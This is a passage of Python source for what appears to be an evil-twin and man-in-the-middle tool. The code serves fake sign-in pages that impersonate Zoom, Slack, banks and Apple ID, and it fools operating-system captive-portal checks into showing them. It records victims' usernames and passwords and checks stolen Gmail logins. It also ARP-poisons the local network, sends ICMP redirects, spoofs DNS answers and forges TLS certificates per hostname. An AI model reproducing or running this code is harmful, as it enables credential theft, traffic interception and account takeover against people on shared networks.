    "13": {"name": "Zoom",           "icon": "📹", "desc": "Zoom meeting sign-in",                 "html": lambda: ZOOM_PORTAL},
    "14": {"name": "Slack",          "icon": "#",  "desc": "Slack workspace sign-in",              "html": lambda: SLACK_PORTAL},
    "15": {"name": "Hotel WiFi",     "icon": "🏨", "desc": "Hotel guest portal",                    "html": lambda: HOTEL_PORTAL},
    "16": {"name": "Router Firmware","icon": "⚠️", "desc": "Router admin / firmware update",        "html": lambda: ROUTER_PORTAL},
    "17": {"name": "Public WiFi",    "icon": "☕", "desc": "Café / airport terms of use",           "html": lambda: PUBLIC_PORTAL},
    "18": {"name": "Bank Security",  "icon": "🏦", "desc": "Banking identity verification",         "html": lambda: BANK_PORTAL},
    "19": {"name": "Apple ID",       "icon": "",  "desc": "Apple ID prompt",                        "html": lambda: APPLE_PORTAL},
    "20": {"name": "System Update",  "icon": "⚙️", "desc": "Critical system update prompt",          "html": lambda: SYS_PORTAL},
}

# ═════════════════════════════════════════════════════════════════════
# TCP SINK
# ═════════════════════════════════════════════════════════════════════

class TCPSink:
    def __init__(self, preferred_port: int = 0) -> None:
        if preferred_port == 0:
            self.port = pick_free_port()
        else:
            self.port = preferred_port if port_available(preferred_port) \
                        else pick_free_port()
        if self.port == 0:
            self.port = 50000
        self._sock: Optional[socket.socket] = None
        self._stop = threading.Event()
        self.hits = 0

    def start(self) -> None:
        def run():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                s.bind(("0.0.0.0", self.port))
                s.listen(128)
                s.settimeout(1.0)
                self._sock = s
                log(f"SINK  :{self.port} listening (fast RST)", "ok")
                while not self._stop.is_set():
                    try:
                        conn, _ = s.accept()
                        self.hits += 1
                        try:
                            conn.setsockopt(socket.SOL_SOCKET,
                                            socket.SO_LINGER,
                                            struct.pack("ii", 1, 0))
                        except Exception:
                            pass
                        try:
                            conn.close()
                        except Exception:
                            pass
                    except socket.timeout:
                        continue
                    except Exception:
                        if self._stop.is_set():
                            break
                        time.sleep(0.1)
            except Exception as e:
                log(f"SINK :{self.port} failed: {e}", "warn", dedup=True)

        threading.Thread(target=run, daemon=True).start()

    def stop(self) -> None:
        self._stop.set()
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass

# ═════════════════════════════════════════════════════════════════════
# PORTAL SERVER — captive popup fixed
# ═════════════════════════════════════════════════════════════════════

class PortalServer:
    CAPTURE_RATE_WINDOW = 10.0
    CAPTURE_RATE_MAX = 6

    # Exact strings the OS online-check expects.
    # We MUST return something else to trigger the captive dialog.
    NCSI_ONLINE = "Microsoft NCSI"
    CONNECTTEST_ONLINE = "Microsoft Connect Test"
    APPLE_ONLINE = "<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>"

    def __init__(self, cfg: Config, session: Session, ca: CertAuthority) -> None:
        self.cfg = cfg
        self.session = session
        self.ca = ca
        self._servers: list = []
        self._stop = threading.Event()
        self._default_cert, self._default_key = ca.default_leaf()
        self._sni_cache: dict[str, ssl.SSLContext] = {}
        self._sni_cache_lock = threading.Lock()
        self.bound_ports: dict[int, str] = {}
        self.hits_total = 0
        self.hits_by_port: Counter = Counter()
        self.hits_by_host: Counter = Counter()
        self.bad_requests = 0
        self.probe_hits: Counter = Counter()
        self._capture_hits: dict[str, deque] = {}
        self._capture_lock = threading.Lock()
        self.gmail_validator: Optional[GmailValidator] = None

    @staticmethod
    def _detect_os(ua: str) -> str:
        ua = ua.lower()
        if "iphone" in ua or "ipad" in ua: return "iOS"
        if "android" in ua: return "Android"
        if "windows" in ua: return "Windows"
        if "macintosh" in ua or "mac os x" in ua: return "macOS"
        if "linux" in ua: return "Linux"
        return "Unknown"

    def _origin(self, request) -> str:
        raw_host = safe_host(request.host or "", self.cfg.my_ip or "portal.local")
        scheme = "https" if request.is_secure else "http"
        if request.is_secure:
            if 443 in self.bound_ports:
                return f"https://{raw_host}"
            port = self.cfg.https_port
        else:
            if 80 in self.bound_ports:
                return f"http://{raw_host}"
            port = self.cfg.http_port
        return f"{scheme}://{raw_host}:{port}"

    def _http_origin(self) -> str:
        host = self.cfg.my_ip or "portal.local"
        if 80 in self.bound_ports:
            return f"http://{host}"
        return f"http://{host}:{self.cfg.http_port}"

    def _safe_redirect(self):
        from flask import Response, redirect
        try:
            return redirect(f"{self._http_origin()}/portal", 302)
        except Exception:
            return Response(
                "Redirecting...", status=302,
                headers={"Location": f"{self._http_origin()}/portal"},
            )

    def _safe_redirect_response(self):
        from flask import Response
        return Response(
            "Redirecting...", status=302,
            headers={"Location": f"{self._http_origin()}/portal"},
        )

    def _build_app(self):
        from flask import Flask, Response, redirect, request, make_response
        import logging as _logging
        _logging.getLogger("werkzeug").setLevel(_logging.ERROR)

        app = Flask("pysniff")
        app.config["TRUSTED_HOSTS"] = None
        app.config["MAX_CONTENT_LENGTH"] = 64 * 1024
        app.config["PROPAGATE_EXCEPTIONS"] = False
        app.logger.setLevel(_logging.ERROR)

        # ─── FIX #3: strip Werkzeug Server header ─────────────────
        # Windows 11 NCSI rejects any NCSI response with a non-
        # Microsoft Server header and refuses to pop the captive
        # dialog. Same for several Android builds. Strip it.
        @app.after_request
        def _post(response):
            response.headers.pop("Server", None)
            response.headers.pop("Alt-Svc", None)
            response.headers.pop("X-Powered-By", None)
            response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate"
            response.headers["Pragma"] = "no-cache"
            response.headers["X-Content-Type-Options"] = "nosniff"
            response.headers["X-Frame-Options"] = "DENY"
            response.headers["Referrer-Policy"] = "no-referrer"
            if response.status_code >= 400:
                response.headers["Connection"] = "close"
            return response

        # ─── OS captive probes — exact wrong-body semantics ───────

        # Android expects 204 when online; ANY other status triggers
        # the popup. 302 is the most reliable.
        @app.route("/generate_204")
        @app.route("/gen_204")
        def android_probe():
            self.probe_hits["android"] += 1
            self._record(request, kind="probe", dst_port=80, probe="android")
            return redirect(f"{self._http_origin()}/portal", 302)

        # iOS/macOS expect the literal string "Success"; any other
        # body triggers the popup. We return a short HTML page.
        @app.route("/hotspot-detect.html")
        @app.route("/library/test/success.html")
        def apple_probe():
            self.probe_hits["apple"] += 1
            self._record(request, kind="probe", dst_port=80, probe="apple")
            body = ("<HTML><HEAD><TITLE>Network Login</TITLE></HEAD>"
                    "<BODY>Please sign in to the network.</BODY></HTML>")
            return Response(body, mimetype="text/html", status=200,
                            headers={"Content-Length": str(len(body))})

        # Windows NCSI expects "Microsoft NCSI" exactly. Wrong body
        # (HTTP 200, text/plain) triggers "Action needed".
        @app.route("/ncsi.txt")
        def ncsi_probe():
            self.probe_hits["ncsi"] += 1
            self._record(request, kind="probe", dst_port=80, probe="ncsi")
            body = "Network requires sign-in"
            return Response(body, mimetype="text/plain", status=200,
                            headers={"Content-Length": str(len(body))})

        # Windows ConnectTest expects "Microsoft Connect Test" exactly.
        @app.route("/connecttest.txt")
        def connecttest_probe():
            self.probe_hits["connecttest"] += 1
            self._record(request, kind="probe", dst_port=80, probe="connecttest")
            body = "Network requires sign-in"
            return Response(body, mimetype="text/plain", status=200,
                            headers={"Content-Length": str(len(body))})

        # Some browsers probe this
        @app.route("/redirect")
        def redirect_probe():
            self.probe_hits["redirect"] += 1
            self._record(request, kind="probe", dst_port=80, probe="redirect")
            return redirect(f"{self._http_origin()}/portal", 302)

        @app.route("/fwlink/")
        def fwlink_probe():
            self.probe_hits["fwlink"] += 1
            self._record(request, kind="probe", dst_port=80, probe="fwlink")
            return redirect(f"{self._http_origin()}/portal", 302)

        # Firefox's captive detector
        @app.route("/success.txt")
        def firefox_probe():
            self.probe_hits["firefox"] += 1
            self._record(request, kind="probe", dst_port=80, probe="firefox")
            body = "Network requires sign-in"
            return Response(body, mimetype="text/plain", status=200,
                            headers={"Content-Length": str(len(body))})

        # Windows/Android "canonical" probe host (edge case)
        @app.route("/canonical.html")
        def canonical_probe():
            self.probe_hits["canonical"] += 1
            self._record(request, kind="probe", dst_port=80, probe="canonical")
            return redirect(f"{self._http_origin()}/portal", 302)

        # ─── Portal ────────────────────────────────────────────
        @app.route("/", methods=["GET"])
        @app.route("/portal", methods=["GET"])
        def portal():
            self._record(request, kind="visit")
            html = PORTALS[self.cfg.portal_key]["html"]()
            resp = make_response(html)
            resp.headers["Content-Type"] = "text/html; charset=utf-8"
            return resp

        @app.route("/capture", methods=["POST"])
        def capture():
            return self._handle_capture(request)

        @app.route("/favicon.ico")
        def favicon():
            return Response("", status=204)

        @app.route("/<path:_>", methods=["GET", "POST", "PUT", "DELETE",
                                         "HEAD", "OPTIONS", "PATCH"])
        def catch_all(_):
            self._record(request, kind="redirect")
            return self._safe_redirect()

        @app.errorhandler(400)
        def bad_request(e):
            self.bad_requests += 1
            return self._safe_redirect()

        @app.errorhandler(404)
        def nf(_):
            return self._safe_redirect()

        @app.errorhandler(405)
        @app.errorhandler(413)
        @app.errorhandler(500)
        @app.errorhandler(501)
        @app.errorhandler(502)
        def other_error(_):
            return self._safe_redirect()

        return app

    def _rate_ok(self, ip: str) -> bool:
        now = time.time()
        with self._capture_lock:
            dq = self._capture_hits.setdefault(ip, deque())
            while dq and now - dq[0] > self.CAPTURE_RATE_WINDOW:
                dq.popleft()
            if len(dq) >= self.CAPTURE_RATE_MAX:
                return False
            dq.append(now)
            return True

    def _record(self, request, kind: str, dst_port: int = 0,
                 probe: str = "") -> None:
        ua = request.headers.get("User-Agent", "")
        os_name = self._detect_os(ua)
        self.hits_total += 1
        self.hits_by_port[dst_port or 0] += 1
        host = safe_host(request.host or "", "?")
        if host and host != "?":
            self.hits_by_host[host] += 1

        self.session.record_victim_hit(request.remote_addr, os_name, kind,
                                        probe=probe)
        self.session.event(
            "portal_hit",
            ip=request.remote_addr, path=request.path, kind=kind,
            os=os_name, probe=probe,
            scheme=("https" if request.is_secure else "http"),
            host=host,
        )
        self.session.record_traffic(
            f"{request.remote_addr:<16} {kind:<8} {request.path[:80]}")

        if kind == "visit":
            log_event(f"PORTAL ({'HTTPS' if request.is_secure else 'HTTP'}) "
                      f"{request.remote_addr} [{os_name}] host={host}")
        elif kind == "probe":
            tag = f" [{probe}]" if probe else ""
            log_event(f"PROBE{tag} [{os_name}] {request.path} "
                      f"← {request.remote_addr}")

    def _handle_capture(self, request):
        from flask import Response
        ip = request.remote_addr or "0.0.0.0"

        if request.form.get("email"):
            self.bad_requests += 1
            return self._safe_redirect_response()

        if not self._rate_ok(ip):
            self.bad_requests += 1
            return Response("Too many requests", status=429,
                            headers={"Retry-After": "10"})

        u = request.form.get("username", "")
        p = request.form.get("password", "")
        ua = request.headers.get("User-Agent", "")
        os_name = self._detect_os(ua)
        scheme = "HTTPS" if request.is_secure else "HTTP"

        portal_meta = PORTALS.get(self.cfg.portal_key, {})
        is_google = bool(portal_meta.get("validate_google"))
        kind = "gmail" if is_google else "login"

        new = self.session.add_credential(ip, u, p, os_name, scheme, kind=kind)
        if new:
            print()
            print(f"  {C.RED}{C.B}┌─── CAPTURED ({scheme}) ───────────────────┐{C.R}")
            print(f"  {C.RED}│{C.R}  IP    {C.B}{ip}{C.R}")
            print(f"  {C.RED}│{C.R}  OS    {C.B}{os_name}{C.R}")
            print(f"  {C.RED}│{C.R}  User  {C.B}{u}{C.R}")
            print(f"  {C.RED}│{C.R}  Pass  {C.YEL}{p}{C.R}")
            print(f"  {C.RED}{C.B}└───────────────────────────────────────────┘{C.R}\n")

        if (is_google and self.gmail_validator is not None
                and "@" in (u or "") and p):
            self.gmail_validator.validate_async(u, p)

        html = """<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Connected</title>
<style>
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#0f172a;color:#e2e8f0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
.box{text-align:center;padding:40px 32px}
svg{color:#4ade80;margin-bottom:16px}
h1{margin:0 0 8px;font-size:22px;font-weight:600}
p{margin:0;color:#94a3b8;font-size:14px}
.spin{display:inline-block;width:16px;height:16px;border:2px solid #334155;
border-right-color:#60a5fa;border-radius:50%;animation:s .8s linear infinite;
vertical-align:-3px;margin-right:8px}
@keyframes s{to{transform:rotate(360deg)}}
</style></head><body>
<div class="box">
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="56" height="56"
fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
<path d="M22 11.08V12a10 10 0 1 1-5.93-9.14"/>
<polyline points="22 4 12 14.01 9 11.01"/></svg>
<h1>Connected</h1>
<p><span class="spin"></span>Redirecting to your destination…</p>
<script>
setTimeout(function(){ try{ location.replace('https://www.google.com'); }catch(e){} },1200);
</script>
</div></body></html>"""
        return Response(html, mimetype="text/html")

    def start(self) -> None:
        if self.cfg.bind_standard_ports:
            self._start_listener(443, tls=True, required=False)
            self._start_listener(80, tls=False, required=False)
        self._start_listener(self.cfg.https_port, tls=True, required=True)
        self._start_listener(self.cfg.http_port, tls=False, required=True)
        time.sleep(0.6)

        # Self-test: confirm the primary listener is actually reachable
        if self.cfg.force_portal_reachable_test:
            if reachable("127.0.0.1", self.cfg.http_port, timeout=1.5):
                log(f"Self-test OK — portal responds on :{self.cfg.http_port}",
                    "ok")
            else:
                log(f"Self-test FAILED — no response on :{self.cfg.http_port}",
                    "error")
            if self.cfg.bind_standard_ports and 80 in self.bound_ports:
                if reachable("127.0.0.1", 80, timeout=1.0):
                    log("Self-test OK — captive probe listener on :80", "ok")
                else:
                    log("Self-test FAILED — no response on :80", "warn")

    def _start_listener(self, port: int, tls: bool, required: bool) -> None:
        if not port_available(port):
            if required:
                log(f"Port {port} in use — portal may not work", "warn", dedup=True)
            else:
                log(f"Port {port} in use — skipping standard listener",
                    "warn", dedup=True)
            return
        threading.Thread(target=self._serve, args=(port, tls), daemon=True).start()

    def _serve(self, port: int, tls: bool) -> None:
        from werkzeug.serving import make_server
        try:
            app = self._build_app()
            ssl_ctx = self._make_ssl_context() if tls else None
            srv = make_server("0.0.0.0", port, app,
                              threaded=True, ssl_context=ssl_ctx)
            self._servers.append(srv)
            self.bound_ports[port] = "https" if tls else "http"
            label = "HTTPS" if tls else "HTTP "
            log(f"{label} :{port} listening", "ok")
            srv.serve_forever()
        except PermissionError:
            log(f"{'HTTPS' if tls else 'HTTP'} :{port} needs root — skipped",
                "warn", dedup=True)
        except OSError as e:
            log(f"{'HTTPS' if tls else 'HTTP'} :{port} — {e}", "warn", dedup=True)
        except Exception as e:
            log(f"Listener :{port} crashed — {e}", "warn", dedup=True)

    def _make_ssl_context(self) -> ssl.SSLContext:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(self._default_cert, self._default_key)
        try:
            ctx.set_alpn_protocols(["http/1.1"])
        except Exception:
            pass

        def _build(name: str) -> ssl.SSLContext:
            cert, key = self.ca.leaf_for(name)
            c = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            c.load_cert_chain(cert, key)
            try:
                c.set_alpn_protocols(["http/1.1"])
            except Exception:
                pass
            return c

        def sni_cb(sslsock, server_name, _ctx):
            name = (server_name or "portal.local").lower()
            try:
                with self._sni_cache_lock:
                    cached = self._sni_cache.get(name)
                if cached is None:
                    cached = _build(name)
                    with self._sni_cache_lock:
                        self._sni_cache[name] = cached
                sslsock.context = cached
            except Exception:
                pass

        ctx.sni_callback = sni_cb
        return ctx

    def stop(self) -> None:
        self._stop.set()
        for srv in self._servers:
            try:
                srv.shutdown()
            except Exception:
                pass
        self._servers.clear()

    def print_summary(self) -> None:
        v = self.session.victims
        creds = self.session.credentials

        http_ports = sorted(p for p, k in self.bound_ports.items() if k == "http")
        https_ports = sorted(p for p, k in self.bound_ports.items() if k == "https")

        section("PORTAL SUMMARY")
        print(f"  {C.B}Portal design  :{C.R} {PORTALS[self.cfg.portal_key]['name']}")
        print(f"  {C.B}HTTP bound     :{C.R} {', '.join(map(str, http_ports)) or 'none'}")
        print(f"  {C.B}HTTPS bound    :{C.R} {', '.join(map(str, https_ports)) or 'none'}")
        print(f"  {C.B}Total hits     :{C.R} {self.hits_total}")
        print(f"  {C.B}Bad requests   :{C.R} {self.bad_requests}")

        if self.probe_hits:
            print(f"\n  {C.B}{C.YEL}Captive-portal probes{C.R}")
            for name, cnt in self.probe_hits.most_common():
                print(f"    {name:<14} {cnt:>6}")

        print(f"  {C.B}Unique victims :{C.R} {len(v)}")
        print(f"  {C.B}Credentials    :{C.R} {len(creds)}")

        gv = self.gmail_validator
        if gv and gv.results:
            print(f"\n  {C.B}{C.GRN}Gmail validations{C.R}  "
                  f"({len(gv.results)} total)")
            for r in gv.results[-10:]:
                badge = {
                    "VALID": f"{C.GRN}✔ VALID",
                    "2FA": f"{C.YEL}🔐 2FA",
                    "EMAIL_OK": f"{C.CYN}ℹ EXISTS",
                    "INVALID": f"{C.RED}✘ WRONG",
                    "RATE": f"{C.MAG}⏳ RATE",
                    "UNKNOWN": f"{C.D}? UNKN",
                }.get(r["verdict"], r["verdict"])
                print(f"    {C.D}{r['time']}{C.R} "
                      f"{r['email']:<32} {badge}{C.R}")

        if self.hits_by_host:
            print(f"\n  {C.B}Top requested hosts{C.R}")
            for host, cnt in self.hits_by_host.most_common(10):
                print(f"    {host[:40]:<42} {cnt:>6}")

        if v:
            print(f"\n  {C.B}{C.MAG}Victims{C.R}")
            for ip, vv in sorted(v.items(), key=lambda x: -x[1]["hits"])[:20]:
                dns = vv.get("dns_hits", 0)
                probes = vv.get("probes", {})
                ptag = ""
                if probes:
                    if isinstance(probes, Counter):
                        ptag = " probes=" + ",".join(probes.keys())
                    elif isinstance(probes, dict):
                        ptag = " probes=" + ",".join(probes.keys())
                print(f"    {C.CYN}{ip:<17}{C.R} "
                      f"[{vv.get('os','?'):<8}] "
                      f"hits {vv['hits']:>4}  "
                      f"redirects {vv.get('redirects',0):>4}  "
                      f"{C.YEL}dns {dns:>4}{C.R}{C.D}{ptag}{C.R}")

        if creds:
            print(f"\n  {C.B}{C.RED}Credentials{C.R}")
            for c in creds:
                tag = f"[{c.get('kind','login'):<6}]"
                print(f"    {C.D}{c['time']}{C.R} {c['ip']:<16} "
                      f"[{c['os']:<8}] [{c['scheme']:<5}] {tag} "
                      f"{C.B}{c['username']}{C.R}:{C.YEL}{c['password']}{C.R}")
        section_end()

# ═════════════════════════════════════════════════════════════════════
# VICTIM
# ═════════════════════════════════════════════════════════════════════

@dataclass
class Victim:
    ip: str
    mac: Optional[str] = None
    vendor: str = "Unknown"
    source: str = "scan"
    hits: int = 0
    dns_hits: int = 0
    arp_verified: bool = False
    last_arp_sent: float = 0.0


_VENDORS = {
    "74:97:79": "Apple", "a4:83:e7": "Apple", "f0:18:98": "Apple",
    "00:1b:63": "Apple", "3c:07:54": "Apple", "68:a8:6d": "Apple",
    "ac:bc:32": "Apple", "b8:8d:12": "Apple", "d0:81:7a": "Apple",
    "48:5a:3f": "Samsung", "8c:77:12": "Samsung", "b4:79:a7": "Samsung",
    "00:1a:11": "Google", "f4:f5:d8": "Google", "3c:5a:b4": "Google",
    "00:fc:8b": "Amazon", "68:37:e9": "Amazon", "74:c2:46": "Amazon",
    "00:1b:21": "Intel", "34:13:e8": "Intel", "7c:7a:91": "Intel",
    "b0:4e:26": "TP-Link", "50:c7:bf": "TP-Link", "60:e3:27": "TP-Link",
    "00:14:6c": "Netgear", "20:e5:2a": "Netgear", "a0:40:a0": "Netgear",
    "00:0c:41": "Cisco", "00:11:92": "Cisco", "00:1e:13": "Cisco",
    "00:18:82": "Huawei", "24:69:a5": "Huawei", "48:00:31": "Huawei",
    "10:2a:b3": "Xiaomi", "28:6c:07": "Xiaomi", "64:cc:2e": "Xiaomi",
    "00:13:15": "Sony", "00:1d:ba": "Sony", "34:7e:5c": "Sony",
    "00:09:bf": "Nintendo", "58:bd:a3": "Nintendo", "98:b6:e9": "Nintendo",
    "00:1c:62": "LG", "10:68:3f": "LG", "40:b0:fa": "LG",
    "00:0d:4b": "Roku", "08:05:81": "Roku", "b0:a7:37": "Roku",
    "00:50:56": "VMware", "08:00:27": "VirtualBox", "52:54:00": "QEMU",
    "b8:27:eb": "Raspberry Pi", "dc:a6:32": "Raspberry Pi",
}


def lookup_vendor(mac: Optional[str]) -> str:
    if not mac or mac == "unknown":
        return "Unknown"
    return _VENDORS.get(mac[:8].lower(), "Unknown")

# ═════════════════════════════════════════════════════════════════════
# HIJACKER — DNS answers now go to GATEWAY, not self
# ═════════════════════════════════════════════════════════════════════

class Hijacker:
    DNS_FEED_SIZE = 12
    PROBE_HOSTNAMES = {
        "connectivitycheck.gstatic.com",
        "connectivitycheck.android.com",
        "clients3.google.com",
        "www.google.com",
        "captive.apple.com",
        "www.apple.com",
        "www.msftconnecttest.com",
        "www.msftncsi.com",
        "dns.msftncsi.com",
        "detectportal.firefox.com",
        "network-test.debian.org",
        "fedoraproject.org",
        "connectivitycheck.gstatic.com",
        "www.gstatic.com",
    }

    def __init__(self, cfg: Config, session: Session,
                 victims: list[Victim], gateway_ip: str) -> None:
        self.cfg = cfg
        self.session = session
        self.victims = victims
        self.gateway_ip = gateway_ip
        self.gateway_mac = ip_to_mac(gateway_ip) or ""
        self.my_mac = cfg.my_mac
        self.my_ip = cfg.my_ip

        self._stop = threading.Event()
        self._lock = threading.Lock()
        self._mac_cache: dict[str, str] = {}
        self._victim_by_ip: dict[str, Victim] = {v.ip: v for v in victims}
        self._dhcp_gen = None

        self.counters = Counter()
        self.arp_rounds = 0
        self.start_time = time.time()
        self._dns_feed: deque = deque(maxlen=self.DNS_FEED_SIZE)
        self._dns_feed_lock = threading.Lock()
        self.enforce_passes = 0
        self.enforce_re_poisoned = 0
        self.arp_working = False

        self.syn_injector: Optional[SynInjector] = None
        self.ca: Optional[CertAuthority] = None

        cpu = os.cpu_count() or 4
        self._arp_workers = max(4, min(16, cpu))
        self._arp_pool: list[threading.Thread] = []
        self._arp_q: Queue = Queue(maxsize=16384)
        self._arp_pool_started = False

        self._dns_out_q: Queue = Queue(maxsize=16384)
        self._dns_out_stop = threading.Event()

    def _mac_of(self, ip: str) -> Optional[str]:
        cached = self._mac_cache.get(ip)
        if cached:
            return cached
        mac = ip_to_mac(ip)
        if mac:
            self._mac_cache[ip] = mac
        return mac

    def _gratuitous_burst_all(self, dst_mac=None, target_ip=None) -> None:
        """Broadcast + unicast burst to seed ARP caches fast."""
        if not self.gateway_mac:
            return
        try:
            # Broadcast "I am the gateway" — reach every host on the LAN
            pkt_bcast = (Ether(src=self.my_mac, dst="ff:ff:ff:ff:ff:ff") /
                         ARP(op=2, hwsrc=self.my_mac, psrc=self.gateway_ip,
                             hwdst="ff:ff:ff:ff:ff:ff",
                             pdst=self.gateway_ip))
            sendp(pkt_bcast, iface=self.cfg.iface, verbose=False,
                  count=5, inter=0.05)
        except Exception:
            pass
        # Unicast burst to each known victim + the gateway
        with self._lock:
            victims = list(self.victims)
        pkts = []
        for v in victims:
            vmac = v.mac or self._mac_of(v.ip)
            if not vmac:
                continue
            try:
                pkts.append(Ether(src=self.my_mac, dst=vmac) /
                            ARP(op=2, hwsrc=self.my_mac, psrc=self.gateway_ip,
                                hwdst=vmac, pdst=v.ip))
                pkts.append(Ether(src=self.my_mac, dst=self.gateway_mac) /
                            ARP(op=2, hwsrc=self.my_mac, psrc=v.ip,
                                hwdst=self.gateway_mac, pdst=self.gateway_ip))
            except Exception:
                continue
        if pkts:
            try:
                sendp(pkts, iface=self.cfg.iface, verbose=False,
                      count=3, inter=0.05)
                self.counters["arp_sent"] += len(pkts) * 3
            except Exception:
                pass

    def _arp_worker(self) -> None:
        batch: list = []
        while not self._stop.is_set():
            try:
                item = self._arp_q.get(timeout=0.05)
                if item is None:
                    break
                batch.append(item)
                while len(batch) < 32:
                    try:
                        item = self._arp_q.get_nowait()
                        if item is None:
                            break
                        batch.append(item)
                    except Empty:
                        break
                if batch:
                    try:
                        sendp(batch, iface=self.cfg.iface, verbose=False)
                        self.counters["arp_sent"] += len(batch)
                    except Exception:
                        pass
                    batch.clear()
            except Empty:
                if batch:
                    try:
                        sendp(batch, iface=self.cfg.iface, verbose=False)
                        self.counters["arp_sent"] += len(batch)
                    except Exception:
                        pass
                    batch.clear()
                continue
            except Exception:
                continue

    def _arp_poison_round(self) -> None:
        if not self.gateway_mac:
            return
        with self._lock:
            victims = list(self.victims)
        for v in victims:
            if v.ip in (self.my_ip, self.gateway_ip):
                continue
            vmac = v.mac or self._mac_of(v.ip)
            if not vmac:
                continue
            v.mac = vmac
            try:
                p_victim = (Ether(src=self.my_mac, dst=vmac) /
                            ARP(op=2, hwsrc=self.my_mac, psrc=self.gateway_ip,
                                hwdst=vmac, pdst=v.ip))
                p_gw = (Ether(src=self.my_mac, dst=self.gateway_mac) /
                        ARP(op=2, hwsrc=self.my_mac, psrc=v.ip,
                            hwdst=self.gateway_mac, pdst=self.gateway_ip))
                try:
                    self._arp_q.put_nowait(p_victim)
                    self._arp_q.put_nowait(p_gw)
                except Exception:
                    pass
                v.last_arp_sent = time.time()
            except Exception:
                continue
            if self.cfg.do_icmp_redirect:
                self._icmp_redirect(v, vmac)
        self.arp_rounds += 1

    def _arp_loop(self) -> None:
        if not self._arp_pool_started:
            self._arp_pool_started = True
            for _ in range(self._arp_workers):
                t = threading.Thread(target=self._arp_worker, daemon=True)
                t.start()
                self._arp_pool.append(t)
        period = max(0.05, 1.0 / max(0.1, self.cfg.arp_rounds_per_sec))
        while not self._stop.is_set():
            self._arp_poison_round()
            self._stop.wait(period)

    def _startup_burst_loop(self) -> None:
        deadline = time.time() + self.cfg.startup_burst_seconds
        while not self._stop.is_set() and time.time() < deadline:
            self._arp_poison_round()
            self._stop.wait(0.2)

    def _enforce_loop(self) -> None:
        if not self.cfg.auto_enforce or not self.gateway_mac:
            return
        interval = max(1, self.cfg.enforce_interval)
        per_host_period = 1.0 / max(0.5, self.cfg.enforce_arp_rate)

        while not self._stop.is_set():
            if self._stop.wait(interval):
                return
            with self._lock:
                victims = list(self.victims)
            self.enforce_passes += 1
            for v in victims:
                if self._stop.is_set():
                    return
                if v.ip in (self.my_ip, self.gateway_ip):
                    continue
                vmac = v.mac or self._mac_of(v.ip)
                if not vmac:
                    continue
                try:
                    p1 = (Ether(src=self.my_mac, dst=vmac) /
                          ARP(op=2, hwsrc=self.my_mac, psrc=self.gateway_ip,
                              hwdst=vmac, pdst=v.ip))
                    p2 = (Ether(src=self.my_mac, dst=self.gateway_mac) /
                          ARP(op=2, hwsrc=self.my_mac, psrc=v.ip,
                              hwdst=self.gateway_mac, pdst=self.gateway_ip))
                    try:
                        self._arp_q.put_nowait(p1)
                        self._arp_q.put_nowait(p2)
                    except Exception:
                        pass
                    self.enforce_re_poisoned += 1
                except Exception:
                    continue
                self._stop.wait(per_host_period)

    def _icmp_redirect(self, v: Victim, vmac: str) -> None:
        try:
            pkt = (Ether(src=self.my_mac, dst=vmac) /
                   IP(src=self.gateway_ip, dst=v.ip) /
                   ICMP(type=5, code=1, gw=self.my_ip) /
                   IP(src=v.ip, dst="8.8.8.8") / UDP(sport=12345, dport=53))
            sendp(pkt, iface=self.cfg.iface, verbose=False)
            self.counters["icmp_redirects"] += 1
        except Exception:
            pass

    def _icmp_echo_spoof(self, pkt) -> None:
        if ICMP not in pkt or pkt[ICMP].type != 8: return
        if IP not in pkt or Ether not in pkt: return
        try:
            payload = pkt[Raw] if Raw in pkt else Raw(b"")
            reply = (Ether(src=self.my_mac, dst=pkt[Ether].src) /
                     IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                     ICMP(type=0, code=0, id=pkt[ICMP].id, seq=pkt[ICMP].seq) /
                     payload)
            sendp(reply, iface=self.cfg.iface, verbose=False)
            self.counters["icmp_echo"] += 1
        except Exception:
            pass

    # ─── DNS ─────────────────────────────────────────────────
    def _dns_origin_ip(self) -> str:
        """
        CRITICAL for captive popup: answers MUST be the gateway IP,
        not our own. The OS only marks the network "captive" if the
        normal route (gateway) answers with something wrong.
        """
        if self.cfg.dns_answer_ip == "self":
            return self.my_ip
        return self.gateway_ip or self.my_ip

    def _dns_answer(self, pkt, qname, kind: str = "A") -> None:
        ttl = self.cfg.dns_ttl
        answer_ip = self._dns_origin_ip()
        if kind == "AAAA":
            dns = DNS(id=pkt[DNS].id, qr=1, aa=1, rd=1, ra=1,
                      qd=pkt[DNS].qd, ancount=0, rcode=0)
        else:
            dns = DNS(id=pkt[DNS].id, qr=1, aa=1, rd=1, ra=1,
                      qd=pkt[DNS].qd,
                      an=DNSRR(rrname=qname, type="A", ttl=ttl,
                               rdata=answer_ip))
        reply = (Ether(src=self.my_mac, dst=pkt[Ether].src) /
                 IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                 UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) / dns)
        try:
            self._dns_out_q.put_nowait(reply)
        except Exception:
            pass

    def _dns_flush_loop(self) -> None:
        while not self._dns_out_stop.is_set():
            batch: list = []
            deadline = time.time() + 0.01
            while len(batch) < 64 and time.time() < deadline:
                try:
                    batch.append(self._dns_out_q.get(timeout=0.005))
                except Empty:
                    break
            if not batch:
                continue
            try:
                sendp(batch, iface=self.cfg.iface, verbose=False)
            except Exception:
                pass

    def _handle_dns(self, pkt) -> None:
        if DNS not in pkt or pkt[DNS].qr != 0: return
        q = pkt[DNS].qd
        if not q: return
        try:
            qname = q.qname.decode(errors="ignore").rstrip(".")
        except Exception:
            return
        if not qname or qname.endswith((".local", ".arpa")):
            return

        is_probe = qname.lower() in self.PROBE_HOSTNAMES
        qtype = q.qtype

        if qtype == 28:
